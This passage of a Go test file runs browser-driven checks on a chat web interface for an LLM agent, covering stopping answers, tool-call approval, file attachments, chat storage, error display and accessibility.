		}
		started <- true
		<-ctx.Done()
		stopped <- true
		return nil, ctx.Err()
	})
	p := b.open(t, serve(t, Handler(build(t, m), Options{}))+"/")
	for _, stop := range []func(){func() { p.button("Stop") }, func() { p.key("Escape", 27, 0) }} {
		p.button("New chat")
		p.eval(`$('input').focus()`)
		p.insert("Wait")
		p.enter()
		<-started
		p.wait(`$('messages').textContent.includes('Waiting for an answer') && $('send').hidden`)
		stop()
		<-stopped
		p.done()
		p.wait(`!$('send').hidden && $('stop').hidden`)
	}
	p.say("Are you there?")
	p.shows("Here I am.")
	if got := p.eval(`document.querySelectorAll('.error').length`); got != 0.0 {
		t.Errorf("stopping is an error:\n%s", p.text())
	}
}

// What was approved is not sent again if the answer got lost.
func testLostAnswer(t *testing.T, b *browser) {
	for _, way := range []string{"load", "stop"} {
		t.Run(way, func(t *testing.T) {
			started := make(chan bool, 9)
			m := agenttest.Func(func(ctx context.Context, p *llm.Prompt) (*llm.Response, error) {
				if text := string(jsonx.MustMarshal(p.Messages)); strings.Contains(text, "Stop it!") {
					return agenttest.Text("I see.")(ctx, p)
				}
				return agenttest.Call("send", "{}")(ctx, p)
			})
			send := tool.New("send", "Sends all letters.", func(ctx context.Context, _ struct{}) (string, error) {
				started <- true
				<-ctx.Done()
				return "", ctx.Err()
			}, tool.NeedsApproval())
			p := b.open(t, serve(t, Handler(build(t, m, agent.Tools(send)), Options{}))+"/")
			p.say("Send the letters")
			p.click(".tool .ask .main")
			<-started
			if way == "stop" {
				p.wait(`last(current).parts.some(p => p.state === 'input-available')`) // the page knows that it has begun
				p.button("Stop")
				p.done()
			} else {
				p.load("")
			}
			p.wait(`$('messages').textContent.includes(` + quote(map[string]string{"load": "It may have been done or not.", "stop": "This was stopped."}[way]) + `)`)
			p.say("Stop it!")
			p.shows("I see.")
			if len(started) > 0 {
				t.Error("it was sent twice")
			}
		})
	}
}

func testDeleted(t *testing.T, b *browser) {
	started := make(chan bool, 1)
	m := agenttest.Func(func(ctx context.Context, _ *llm.Prompt) (*llm.Response, error) {
		started <- true
		<-ctx.Done()
		return nil, ctx.Err()
	})
	p := b.open(t, serve(t, Handler(build(t, m), Options{}))+"/")
	p.eval(`$('input').focus()`)
	p.insert("Wait")
	p.enter()
	<-started
	p.eval(`{ window.confirm = () => true; window.old = current; remove(current) }`)
	p.wait(`!old.run && !chats.length`)
	p.load("")
	if n := p.eval(`document.querySelectorAll('#chats li').length`); n != 0.0 {
		t.Errorf("%v chats are left", n)
	}
}

func testSettings(t *testing.T, b *browser) {
	plain := agenttest.Script(agenttest.Text("I am small."))
	plain.ModelInfo = llm.Info{Name: "small"}
	smart := model(agenttest.Text("I am smart."), agenttest.Text("Still me."))
	smart.ModelInfo.Profile.Thinking = true
	url := serve(t, Handler(build(t, model()), Options{Models: []Model{{Name: "Small", Model: plain}, {Name: "Smart", Model: smart}},
		Efforts: []llm.Effort{llm.EffortLow, llm.EffortHigh}, Tools: []llm.NativeTool{&native.WebSearch{}, &native.CodeExecution{}}}))
	p := b.open(t, url+"/")
	choose := func(id, value string) {
		p.eval(`$(` + quote(id) + `).value = ` + quote(value) + `, $(` + quote(id) + `).dispatchEvent(new Event('change'))`)
	}
	choose("model", "Smart")
	if got := p.eval(`$('tools').textContent`); got != "Web search" {
		t.Errorf("tools: %q", got)
	}
	p.button("Web search")
	choose("effort", "high")
	p.say("Hi")
	p.shows("I am smart.")
	p.load("")
	if got := p.eval(`$('model').value`); got != "Smart" {
		t.Errorf("the model is %q after loading the page again", got)
	}
	p.say("Again")
	for _, prompt := range smart.Prompts() {
		if len(prompt.NativeTools) != 1 || prompt.Settings.Thinking != llm.EffortHigh {
			t.Errorf("native tools %v, thinking %q", prompt.NativeTools, prompt.Settings.Thinking)
		}
	}
	choose("model", "Small")
	if p.eval(`$('tools').textContent === '' && $('effort-label').hidden`) != true {
		t.Error("the page offers what the model does not support")
	}
	p.say("And you?")
	p.shows("I am small.")
	if got := plain.Prompts()[0]; len(got.NativeTools) > 0 || got.Settings.Thinking != "" {
		t.Errorf("native tools %v, thinking %q", got.NativeTools, got.Settings.Thinking)
	}
	p.quiet(url)
}

func testFiles(t *testing.T, b *browser) {
	m := model(agenttest.Text("A dot."), agenttest.Text("Two."))
	m.ModelInfo.Profile.InputTypes = []string{"image/", "text/"}
	url := serve(t, Handler(build(t, m), Options{Options: ui.Options{MaxBytes: 4000}}))
	p := b.open(t, url+"/")
	dir := t.TempDir()
	png, _ := base64.StdEncoding.DecodeString("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==")
	paths := []string{filepath.Join(dir, "dot.png"), filepath.Join(dir, "notes.txt"), filepath.Join(dir, "large.txt")}
	for i, data := range [][]byte{png, []byte("Some notes"), make([]byte, 5000)} {
		if err := os.WriteFile(paths[i], data, 0o644); err != nil {
			t.Fatal(err)
		}
	}
	var input struct {
		Result struct {
			ID string `json:"objectId"`
		} `json:"result"`
	}
	p.call("Runtime.evaluate", map[string]any{"expression": `$('file')`}, &input)
	p.call("DOM.setFileInputFiles", map[string]any{"files": paths, "objectId": input.Result.ID}, nil)
	p.wait(`$('attachments').children.length === 2`)
	if len(p.dialogs) != 1 || !strings.Contains(p.dialogs[0], "large.txt is too large") {
		t.Errorf("dialogs: %q", p.dialogs)
	}
	p.button("Remove notes.txt")
	p.say("What is this?")
	p.wait(`document.querySelector('.user img')?.naturalWidth === 1`)
	got := string(jsonx.MustMarshal(m.Prompts()[0].Messages))
	if !strings.Contains(got, base64.StdEncoding.EncodeToString(png)) || !strings.Contains(got, "dot.png") || strings.Contains(got, "notes") {
		t.Errorf("the model was given %s", got)
	}
	p.quiet(url)
}

func testServer(t *testing.T, b *browser) {
	chats := &chat.Store{Data: &store.Memory{}}
	m := model(agenttest.Text("First."), agenttest.Text("Second."), agenttest.Text("Third."), agenttest.Text("Fourth."))
	url := serve(t, Handler(build(t, m), Options{Options: ui.Options{Chats: chats}}))
	p := b.open(t, url+"/")
	p.say("One")
	p.say("Two")
	id := p.eval(`current.id`).(string)
	// Another browser sees the same chat and goes on with it.
	p = b.open(t, url+"/#"+id)
	p.wait(`$('messages').textContent.includes('Second.')`)
	p.shows("One", "First.", "Two")
	p.button("Regenerate")
	p.wait(`$('messages').textContent.includes('Third.')`)
	p.say("Three")
	stored, err := chats.Load(t.Context(), "", id)
	if err != nil {
		t.Fatal(err)
	}
	if got := string(jsonx.MustMarshal(stored.Conversation.Messages)); len(stored.Conversation.Messages) != 6 || strings.Contains(got, "Second.") || !strings.Contains(got, "Fourth.") {
		t.Errorf("stored: %s", got)
	}
	p.eval(`document.querySelector('#chats button').click()`)
	p.wait(`$('chats').children.length === 0 && $('messages').children.length === 0`)
	if _, err := chats.Load(t.Context(), "", id); !errors.Is(err, chat.ErrNotFound) {
		t.Errorf("the chat was not deleted: %v", err)
	}
	if len(p.dialogs) != 1 {
		t.Errorf("the user was asked %d times", len(p.dialogs))
	}
	p.quiet(url)
}

// testLoading sends messages before the page or the chat is there. They must not
// go anywhere else, nor replace what is in the chat.
func testLoading(t *testing.T, b *browser) {
	chats := &chat.Store{Data: &store.Memory{}}
	h := Handler(build(t, model(agenttest.Text("First."), agenttest.Text("Second."))), Options{Options: ui.Options{Chats: chats}})
	gates := map[string]chan bool{"/api/configure": make(chan bool, 1), "/api/chats/c1": make(chan bool, 1)}
	url := serve(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if gate := gates[r.URL.Path]; gate != nil {
			select {
			case <-gate:
			case <-r.Context().Done():
			}
		}
		h.ServeHTTP(w, r)
	}))
	if w := ask(h, "POST", local+"/api/chat", say("One", "")); w.Code != 200 {
		t.Fatal(w.Body)
	}
	gates["/api/configure"] <- true
	p := b.open(t, url+"/")
	p.navigate(url + "/?again#c1")
	early := func(when string) {
		p.eval(`$('input').focus()`)
		p.enter()
		if got := p.eval(`[$('input').value, $('send').disabled, !current.run].join()`); got != "Two,true,true" {
			t.Errorf("a message sent %s: %v", when, got)
		}
	}
	p.eval(`$('input').focus()`)
	p.insert("Two")
	early("before the configuration has arrived")
	gates["/api/configure"] <- true
	p.wait(`ready && current.id === 'c1' && current.loading`)
	early("before the chat has arrived")
	gates["/api/chats/c1"] <- true
	p.loaded()
	p.enter()
	p.done()
	p.shows("One", "First.", "Two", "Second.")
	stored, err := chats.Load(t.Context(), "", "c1")
	if err != nil || len(stored.Conversation.Messages) != 4 {
		t.Errorf("%v, stored %s", err, jsonx.MustMarshal(stored))
	}
	if list, err := chats.List(t.Context(), ""); err != nil || len(list) != 1 {
		t.Errorf("%v, there are %d chats", err, len(list))
	}
}

func testErrors(t *testing.T, b *browser) {
	m := model(agenttest.Fail(errors.New("secret detail")), agenttest.Text("Now it works."))
	h := Handler(build(t, m), Options{})
	down := false
	url := serve(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if down && r.Method == "POST" {
			ui.WriteJSON(w, 503, map[string]string{"error": "Closed for today."})
			return
		}
		h.ServeHTTP(w, r)
	}))
	p := b.open(t, url+"/")
	p.say("Hi")
	if p.eval(`document.querySelector('.error[role=alert]') !== null`) != true || strings.Contains(p.text(), "secret") {
		t.Errorf("the page shows %s", p.text())
	}
	p.button("Try again")
	p.wait(`$('messages').textContent.includes('Now it works.')`)
	if p.eval(`document.querySelectorAll('.error').length`) != 0.0 {
		t.Error("the error stays")
	}
	down = true
	p.say("And now?")
	p.shows("Closed for today.", "And now?")
	p.load(url + "/#%")
	p.load(url + "/#unknown")
	if p.text() != "" {
		t.Errorf("an unknown chat shows %s", p.text())
	}
}

func testAccessible(t *testing.T, b *browser) {
	m := model(agenttest.Parts(&llm.ThinkingPart{Text: "Hm"}, &llm.TextPart{Text: "```\nx\n```"}, agenttest.ToolCall("refund", `{"order":"A1","amount":20}`)))
	a, _ := shop(t, m)
	p := b.open(t, serve(t, Handler(a, Options{Models: []Model{{Name: "Other", Model: m}}, Efforts: []llm.Effort{llm.EffortHigh}, Tools: []llm.NativeTool{&native.WebSearch{}}}))+"/")
	p.say("Pay back A1")
	var tree struct {
		Nodes []struct {
			Ignored bool `json:"ignored"`
			Role    struct {
				Value string `json:"value"`
			} `json:"role"`
			Name struct {
				Value string `json:"value"`
			} `json:"name"`
		} `json:"nodes"`
	}
	p.call("Accessibility.getFullAXTree", map[string]any{}, &tree)
	n := 0
	for _, node := range tree.Nodes {
		switch node.Role.Value {
		case "button", "link", "textbox", "combobox", "DisclosureTriangle", "image", "navigation", "log":
			if n++; !node.Ignored && strings.TrimSpace(node.Name.Value) == "" {
				t.Errorf("a %s has no name", node.Role.Value)
			}
		}
	}
	if n < 12 {
		t.Errorf("only %d controls were found", n)
	}
	// Everything can be reached with the Tab key, in the order of the page.
	p.eval(`document.activeElement.blur()`)
	var seen []string
	for range 40 {
		p.key("Tab", 9, 0)
		seen = append(seen, p.eval(`(e => e.id || e.textContent || e.ariaLabel)(document.activeElement)`).(string))
	}
	all := strings.Join(seen, "|")
	at := 0
	for _, want := range []string{"skip", "new", "Pay back A1", "theme", "Approve", "Deny", "input", "attach", "Web search", "effort", "model", "send"} {
		i := strings.Index(all[at:], want)
		if i < 0 {
			t.Errorf("%s cannot be reached in order: %s", want, all)
			break
		}
		at += i
	}
	// On a small screen the chats are behind a button.
	p.call("Emulation.setDeviceMetricsOverride", map[string]any{"width": 390, "height": 780, "deviceScaleFactor": 1, "mobile": true}, nil)
	p.wait(`$('menu').offsetParent && !$('new').offsetParent`)
	if p.eval(`document.documentElement.scrollWidth <= 390`) != true {
		t.Error("the page is wider than the screen")
	}
	p.picture("small")
	p.button("Chats")
	p.wait(`$('new').offsetParent !== null || getComputedStyle($('sidebar')).display === 'block'`)
}
